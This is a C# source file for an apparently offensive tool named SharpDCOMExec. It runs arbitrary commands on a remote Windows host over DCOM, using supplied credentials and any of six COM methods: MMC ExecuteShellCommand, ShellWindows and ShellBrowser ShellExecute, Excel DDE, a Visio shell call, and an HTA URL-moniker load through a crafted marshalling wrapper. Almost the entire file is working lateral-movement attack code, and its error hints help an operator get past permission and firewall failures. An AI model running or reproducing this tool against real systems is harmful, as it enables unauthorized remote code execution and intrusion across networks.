using System;
using System.Collections.Generic;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;
using System.Runtime.InteropServices.ComTypes;

namespace SharpDCOMExec
{
    [StructLayout(LayoutKind.Sequential)]
    public struct MULTI_QI
    {
        public IntPtr pIID;
        [MarshalAs(UnmanagedType.Interface)]
        public object pItf;
        public int hr;
    }

    [StructLayout(LayoutKind.Sequential)]
    public class COSERVERINFO
    {
        public uint dwReserved1;
        [MarshalAs(UnmanagedType.LPWStr)]
        public string pwszName;
        public IntPtr pAuthInfo;
        public uint dwReserved2;
    }

    [StructLayout(LayoutKind.Sequential)]
    public struct COAUTHINFO
    {
        public uint dwAuthnSvc;
        public uint dwAuthzSvc;
        [MarshalAs(UnmanagedType.LPWStr)]
        public string pwszServerPrincName;
        public uint dwAuthnLevel;
        public uint dwImpersonationLevel;
        public IntPtr pAuthIdentityData;
        public uint dwCapabilities;
    }

    [StructLayout(LayoutKind.Sequential)]
    public struct COAUTHIDENTITY
    {
        public IntPtr User;
        public uint UserLength;
        public IntPtr Domain;
        public uint DomainLength;
        public IntPtr Password;
        public uint PasswordLength;
        public uint Flags;
    }

    public struct FILETIME { public int dwLowDateTime; public int dwHighDateTime; }
    public struct ULARGE_INTEGER { public ulong QuadPart; }

    [ComImport, Guid("0000010C-0000-0000-C000-000000000046"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    public interface IPersist { [MethodImpl(MethodImplOptions.PreserveSig | MethodImplOptions.InternalCall)] int GetClassID(out Guid pClassID); }

    [ComImport, Guid("00000109-0000-0000-C000-000000000046"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    public interface IPersistStream : IPersist
    {
        [MethodImpl(MethodImplOptions.PreserveSig | MethodImplOptions.InternalCall)] new int GetClassID(out Guid pClassID);
        [MethodImpl(MethodImplOptions.PreserveSig | MethodImplOptions.InternalCall)] int IsDirty();
        [MethodImpl(MethodImplOptions.InternalCall)] void Load([In][MarshalAs(UnmanagedType.Interface)] IStream pstm);
        [MethodImpl(MethodImplOptions.InternalCall)] void Save([In][MarshalAs(UnmanagedType.Interface)] IStream pstm, [In] int fClearDirty);
        [MethodImpl(MethodImplOptions.InternalCall)] void GetSizeMax([Out][MarshalAs(UnmanagedType.LPArray)] ULARGE_INTEGER[] pcbSize);
    }

    [ComImport, Guid("0000000F-0000-0000-C000-000000000046"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    public interface IMoniker : IPersistStream
    {
        [MethodImpl(MethodImplOptions.PreserveSig | MethodImplOptions.InternalCall)] new int GetClassID(out Guid pClassID);
        [MethodImpl(MethodImplOptions.PreserveSig | MethodImplOptions.InternalCall)] new int IsDirty();
        [MethodImpl(MethodImplOptions.InternalCall)] new void Load([In][MarshalAs(UnmanagedType.Interface)] IStream pstm);
        [MethodImpl(MethodImplOptions.InternalCall)] new void Save([In][MarshalAs(UnmanagedType.Interface)] IStream pstm, [In] int fClearDirty);
        [MethodImpl(MethodImplOptions.InternalCall)] new void GetSizeMax([Out][MarshalAs(UnmanagedType.LPArray)] ULARGE_INTEGER[] pcbSize);
        [MethodImpl(MethodImplOptions.InternalCall)] void BindToObject([In][MarshalAs(UnmanagedType.Interface)] IBindCtx pbc, [In][MarshalAs(UnmanagedType.Interface)] IMoniker pmkToLeft, [In] ref Guid riidResult, [MarshalAs(UnmanagedType.IUnknown)] out object ppvResult);
        [MethodImpl(MethodImplOptions.InternalCall)] void BindToStorage([In][MarshalAs(UnmanagedType.Interface)] IBindCtx pbc, [In][MarshalAs(UnmanagedType.Interface)] IMoniker pmkToLeft, [In] ref Guid riid, [MarshalAs(UnmanagedType.IUnknown)] out object ppvObj);
        [MethodImpl(MethodImplOptions.InternalCall)] void Reduce([In][MarshalAs(UnmanagedType.Interface)] IBindCtx pbc, [In] uint dwReduceHowFar, [In][Out][MarshalAs(UnmanagedType.Interface)] ref IMoniker ppmkToLeft, [MarshalAs(UnmanagedType.Interface)] out IMoniker ppmkReduced);
        [MethodImpl(MethodImplOptions.InternalCall)] void ComposeWith([In][MarshalAs(UnmanagedType.Interface)] IMoniker pmkRight, [In] int fOnlyIfNotGeneric, [MarshalAs(UnmanagedType.Interface)] out IMoniker ppmkComposite);
        [MethodImpl(MethodImplOptions.InternalCall)] void Enum([In] int fForward, [MarshalAs(UnmanagedType.Interface)] out IEnumMoniker ppenumMoniker);
        [MethodImpl(MethodImplOptions.InternalCall)] void IsEqual([In][MarshalAs(UnmanagedType.Interface)] IMoniker pmkOtherMoniker);
        [MethodImpl(MethodImplOptions.InternalCall)] void Hash(out uint pdwHash);
        [MethodImpl(MethodImplOptions.PreserveSig | MethodImplOptions.InternalCall)] int IsRunning([In][MarshalAs(UnmanagedType.Interface)] IBindCtx pbc, [In][MarshalAs(UnmanagedType.Interface)] IMoniker pmkToLeft, [In][MarshalAs(UnmanagedType.Interface)] IMoniker pmkNewlyRunning);
        [MethodImpl(MethodImplOptions.InternalCall)] void GetTimeOfLastChange([In][MarshalAs(UnmanagedType.Interface)] IBindCtx pbc, [In][MarshalAs(UnmanagedType.Interface)] IMoniker pmkToLeft, [Out][MarshalAs(UnmanagedType.LPArray)] FILETIME[] pFileTime);
        [MethodImpl(MethodImplOptions.InternalCall)] void Inverse([MarshalAs(UnmanagedType.Interface)] out IMoniker ppmk);
        [MethodImpl(MethodImplOptions.InternalCall)] void CommonPrefixWith([In][MarshalAs(UnmanagedType.Interface)] IMoniker pmkOther, [MarshalAs(UnmanagedType.Interface)] out IMoniker ppmkPrefix);
        [MethodImpl(MethodImplOptions.InternalCall)] void RelativePathTo([In][MarshalAs(UnmanagedType.Interface)] IMoniker pmkOther, [MarshalAs(UnmanagedType.Interface)] out IMoniker ppmkRelPath);
        [MethodImpl(MethodImplOptions.InternalCall)] void GetDisplayName([In][MarshalAs(UnmanagedType.Interface)] IBindCtx pbc, [In][MarshalAs(UnmanagedType.Interface)] IMoniker pmkToLeft, [MarshalAs(UnmanagedType.LPWStr)] out string ppszDisplayName);
        [MethodImpl(MethodImplOptions.InternalCall)] void ParseDisplayName([In][MarshalAs(UnmanagedType.Interface)] IBindCtx pbc, [In][MarshalAs(UnmanagedType.Interface)] IMoniker pmkToLeft, [In][MarshalAs(UnmanagedType.LPWStr)] string pszDisplayName, out uint pchEaten, [MarshalAs(UnmanagedType.Interface)] out IMoniker ppmkOut);
        [MethodImpl(MethodImplOptions.InternalCall)] void IsSystemMoniker(out uint pdwMksys);
    }

    [ComImport, Guid("00000003-0000-0000-C000-000000000046"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    public interface IMarshal
    {
        [MethodImpl(MethodImplOptions.InternalCall)] void GetUnmarshalClass([In] ref Guid riid, [In] IntPtr pv, [In] uint dwDestContext, [In] IntPtr pvDestContext, [In] uint MSHLFLAGS, out Guid pCid);
        [MethodImpl(MethodImplOptions.InternalCall)] void GetMarshalSizeMax([In] ref Guid riid, [In] IntPtr pv, [In] uint dwDestContext, [In] IntPtr pvDestContext, [In] uint MSHLFLAGS, out uint pSize);
        [MethodImpl(MethodImplOptions.InternalCall)] void MarshalInterface([In][MarshalAs(UnmanagedType.Interface)] IStream pstm, [In] ref Guid riid, [In] IntPtr pv, [In] uint dwDestContext, [In] IntPtr pvDestContext, [In] uint MSHLFLAGS);
        [MethodImpl(MethodImplOptions.InternalCall)] void UnmarshalInterface([In][MarshalAs(UnmanagedType.Interface)] IStream pstm, [In] ref Guid riid, out IntPtr ppv);
        [MethodImpl(MethodImplOptions.InternalCall)] void ReleaseMarshalData([In][MarshalAs(UnmanagedType.Interface)] IStream pstm);
        [MethodImpl(MethodImplOptions.InternalCall)] void DisconnectObject([In] uint dwReserved);
    }

    [Guid("79EAC9C9-BAF9-11CE-8C82-00AA004BA90B"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    interface IPersistMoniker
    {
        void GetClassID(out Guid p0);
        void IsDirty();
        void Load(uint fFullyAvailable, IMoniker pimkName, IBindCtx pibc, uint grfMode);
    }

    class FakeObject : IMarshal, IMoniker
    {
        private IMarshal _marshal;
        public FakeObject(IMoniker moniker) { this._marshal = (IMarshal)moniker; }
        public void GetUnmarshalClass(ref Guid riid, IntPtr pv, uint dwDestContext, IntPtr pvDestContext, uint MSHLFLAGS, out Guid pCid) { _marshal.GetUnmarshalClass(riid, pv, 1, pvDestContext, MSHLFLAGS, out pCid); }
        public void GetMarshalSizeMax(ref Guid riid, IntPtr pv, uint dwDestContext, IntPtr pvDestContext, uint MSHLFLAGS, out uint pSize) { _marshal.GetMarshalSizeMax(riid, pv, 1, pvDestContext, MSHLFLAGS, out pSize); }
        public void MarshalInterface(IStream pstm, ref Guid riid, IntPtr pv, uint dwDestContext, IntPtr pvDestContext, uint MSHLFLAGS) { _marshal.MarshalInterface(pstm, riid, pv, 1, pvDestContext, MSHLFLAGS); }
        public void UnmarshalInterface(IStream pstm, ref Guid riid, out IntPtr ppv) { _marshal.UnmarshalInterface(pstm, ref riid, out ppv); }
        public void ReleaseMarshalData(IStream pstm) { _marshal.ReleaseMarshalData(pstm); }
        public void DisconnectObject(uint dwReserved) { _marshal.DisconnectObject(dwReserved); }
        public int GetClassID(out Guid pClassID) { throw new NotImplementedException(); }
        public int IsDirty() { throw new NotImplementedException(); }
        public void Load(IStream pstm) { throw new NotImplementedException(); }
        public void Save(IStream pstm, int fClearDirty) { throw new NotImplementedException(); }
        public void GetSizeMax(ULARGE_INTEGER[] pcbSize) { throw new NotImplementedException(); }
        public void BindToObject(IBindCtx pbc, IMoniker pmkToLeft, ref Guid riidResult, out object ppvResult) { throw new NotImplementedException(); }
        public void BindToStorage(IBindCtx pbc, IMoniker pmkToLeft, ref Guid riid, out object ppvObj) { throw new NotImplementedException(); }
        public void Reduce(IBindCtx pbc, uint dwReduceHowFar, ref IMoniker ppmkToLeft, out IMoniker ppmkReduced) { throw new NotImplementedException(); }
        public void ComposeWith(IMoniker pmkRight, int fOnlyIfNotGeneric, out IMoniker ppmkComposite) { throw new NotImplementedException(); }
        public void Enum(int fForward, out IEnumMoniker ppenumMoniker) { throw new NotImplementedException(); }
        public void IsEqual(IMoniker pmkOtherMoniker) { throw new NotImplementedException(); }
        public void Hash(out uint pdwHash) { throw new NotImplementedException(); }
        public int IsRunning(IBindCtx pbc, IMoniker pmkToLeft, IMoniker pmkNewlyRunning) { throw new NotImplementedException(); }
        public void GetTimeOfLastChange(IBindCtx pbc, IMoniker pmkToLeft, FILETIME[] pFileTime) { throw new NotImplementedException(); }
        public void Inverse(out IMoniker ppmk) { throw new NotImplementedException(); }
        public void CommonPrefixWith(IMoniker pmkOther, out IMoniker ppmkPrefix) { throw new NotImplementedException(); }
        public void RelativePathTo(IMoniker pmkOther, out IMoniker ppmkRelPath) { throw new NotImplementedException(); }
        public void GetDisplayName(IBindCtx pbc, IMoniker pmkToLeft, out string ppszDisplayName) { throw new NotImplementedException(); }
        public void ParseDisplayName(IBindCtx pbc, IMoniker pmkToLeft, string pszDisplayName, out uint pchEaten, out IMoniker ppmkOut) { throw new NotImplementedException(); }
        public void IsSystemMoniker(out uint pdwMksys) { throw new NotImplementedException(); }
    }

    class Program
    {
        [DllImport("ole32.dll")]
        public static extern void CoCreateInstanceEx([In, MarshalAs(UnmanagedType.LPStruct)] Guid rclsid, [MarshalAs(UnmanagedType.IUnknown)] object pUnkOuter, uint dwClsCtx, COSERVERINFO pServerInfo, uint cmq, [In, Out] MULTI_QI[] pResults);

        [DllImport("urlmon.dll")]
        public static extern int CreateURLMonikerEx(IntPtr punk, [MarshalAs(UnmanagedType.LPWStr)] string pszDisplayName, out IMoniker ppmk, uint flags);

        static void Main(string[] args)
        {
            var methods = new Dictionary<string, Guid>(StringComparer.OrdinalIgnoreCase)
            {
                { "HTA", new Guid("3050F4D8-98B5-11CF-BB82-00AA00BDCE0B") },
                { "MMC", new Guid("49B2791A-B1AE-4C90-9B8E-E860BA07F889") },
                { "SHELLWINDOWS", new Guid("9BA05972-F6A8-11CF-A442-00A0C90A8F39") },
                { "SHELLBROWSER", new Guid("C08AFD90-F2A1-11D1-8455-00A0C91F3880") },
                { "EXCEL", new Guid("00024500-0000-0000-C000-000000000046") },
                { "VISIO", new Guid("00021A53-0000-0000-C000-000000000046") }
            };

            if (args.Length < 3)
            {
                Console.WriteLine("Usage: SharpDCOMExec.exe <Target> <Method> <Command> [User] [Pass]");
                Console.WriteLine("\nMethods:");
                foreach (var m in methods.Keys) Console.WriteLine($"  - {m}");
                return;
            }

            string target = args[0];
            string methodInput = args[1];
            string command = args[2];
            IntPtr pAuthInfo = IntPtr.Zero;

            if (!methods.ContainsKey(methodInput))
            {
                Console.WriteLine($"[-] Error: '{methodInput}' is not a valid method.");
                return;
            }

            Guid clsid = methods[methodInput];

            if (args.Length == 5)
            {
                string fullUser = args[3];
                string pass = args[4];
                string domain = "";
                string user = fullUser;

                if (fullUser.Contains("\\"))
                {
                    domain = fullUser.Split('\\')[0];
                    user = fullUser.Split('\\')[1];
                }
                else if (fullUser.Contains("@"))
                {
                    user = fullUser.Split('@')[0];
                    domain = fullUser.Split('@')[1];
                }

                COAUTHIDENTITY identity = new COAUTHIDENTITY();
                identity.User = Marshal.StringToHGlobalUni(user);
                identity.UserLength = (uint)user.Length;
                identity.Domain = Marshal.StringToHGlobalUni(domain);
                identity.DomainLength = (uint)domain.Length;
                identity.Password = Marshal.StringToHGlobalUni(pass);
                identity.PasswordLength = (uint)pass.Length;
                identity.Flags = 2;

                COAUTHINFO authInfo = new COAUTHINFO();
                authInfo.dwAuthnSvc = 10;
                authInfo.dwAuthzSvc = 0;
                authInfo.pwszServerPrincName = null;
                authInfo.dwAuthnLevel = 6;
                authInfo.dwImpersonationLevel = 3;
                authInfo.pAuthIdentityData = Marshal.AllocHGlobal(Marshal.SizeOf(identity));
                Marshal.StructureToPtr(identity, authInfo.pAuthIdentityData, false);
                authInfo.dwCapabilities = 0;

                pAuthInfo = Marshal.AllocHGlobal(Marshal.SizeOf(authInfo));
                Marshal.StructureToPtr(authInfo, pAuthInfo, false);
            }

            try
            {
                MULTI_QI[] mqi = new MULTI_QI[1];
                mqi[0].pIID = Marshal.AllocCoTaskMem(16);
                Marshal.Copy(new Guid("00000000-0000-0000-C000-000000000046").ToByteArray(), 0, mqi[0].pIID, 16);

                COSERVERINFO serverInfo = new COSERVERINFO { pwszName = target, pAuthInfo = pAuthInfo };
                CoCreateInstanceEx(clsid, null, 0x14, serverInfo, 1, mqi);

                if (mqi[0].hr == 0)
                {
                    dynamic remoteObj = mqi[0].pItf;
                    string methodUpper = methodInput.ToUpper();

                    if (methodUpper == "HTA")
                    {
                        IMoniker moniker;
                        CreateURLMonikerEx(IntPtr.Zero, command, out moniker, 0);
                        ((IPersistMoniker)remoteObj).Load(0, new FakeObject(moniker), null, 0);
                    }
                    else if (methodUpper == "MMC") remoteObj.Document.ActiveView.ExecuteShellCommand(command, null, null, "7");
                    else if (methodUpper == "SHELLWINDOWS") remoteObj.Item().Document.Application.ShellExecute("cmd.exe", "/c " + command, "C:\\Windows\\System32", null, 0);
                    else if (methodUpper == "SHELLBROWSER") remoteObj.Document.Application.ShellExecute("cmd.exe", "/c " + command, "C:\\Windows\\System32", null, 0);
                    else if (methodUpper == "EXCEL") { remoteObj.DisplayAlerts = false; remoteObj.DDEInitiate("cmd.exe", "/c " + command); }
                    else if (methodUpper == "VISIO") remoteObj.ExecuteLine("shell(\"cmd.exe /c " + command + "\")");

                    Console.WriteLine("[+] Dispatched.");
                }
                else
                {
                    string hresult = mqi[0].hr.ToString("X8");
                    string hint = "Unknown error.";

                    switch (hresult)
                    {
                        case "80040154":
                            hint = $"Class not registered. It is likely that the software ({methodInput}) is not installed on the target.";
                            break;
                        case "800702E4":
                            hint = "The requested operation requires elevation.";
                            break;
                        case "80070005":
                            hint = "Access Denied. Check DCOM permissions, 'LocalAccountTokenFilterPolicy', or credentials.";
                            break;
                        case "80004005":
                            hint = "Unspecified failure. If using ShellBrowser, ensure the shell context/desktop is active on the target.";
                            break;
                        case "800706BA":
                            hint = "The RPC server is unavailable. Check Firewall and Port 135.";
                            break;
                    }

                    Console.WriteLine($"[-] Fail: 0x{hresult}");
                    Console.WriteLine($"[-] Hint: {hint}");
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine("[-] Error: " + ex.Message);
            }
        }
    }
}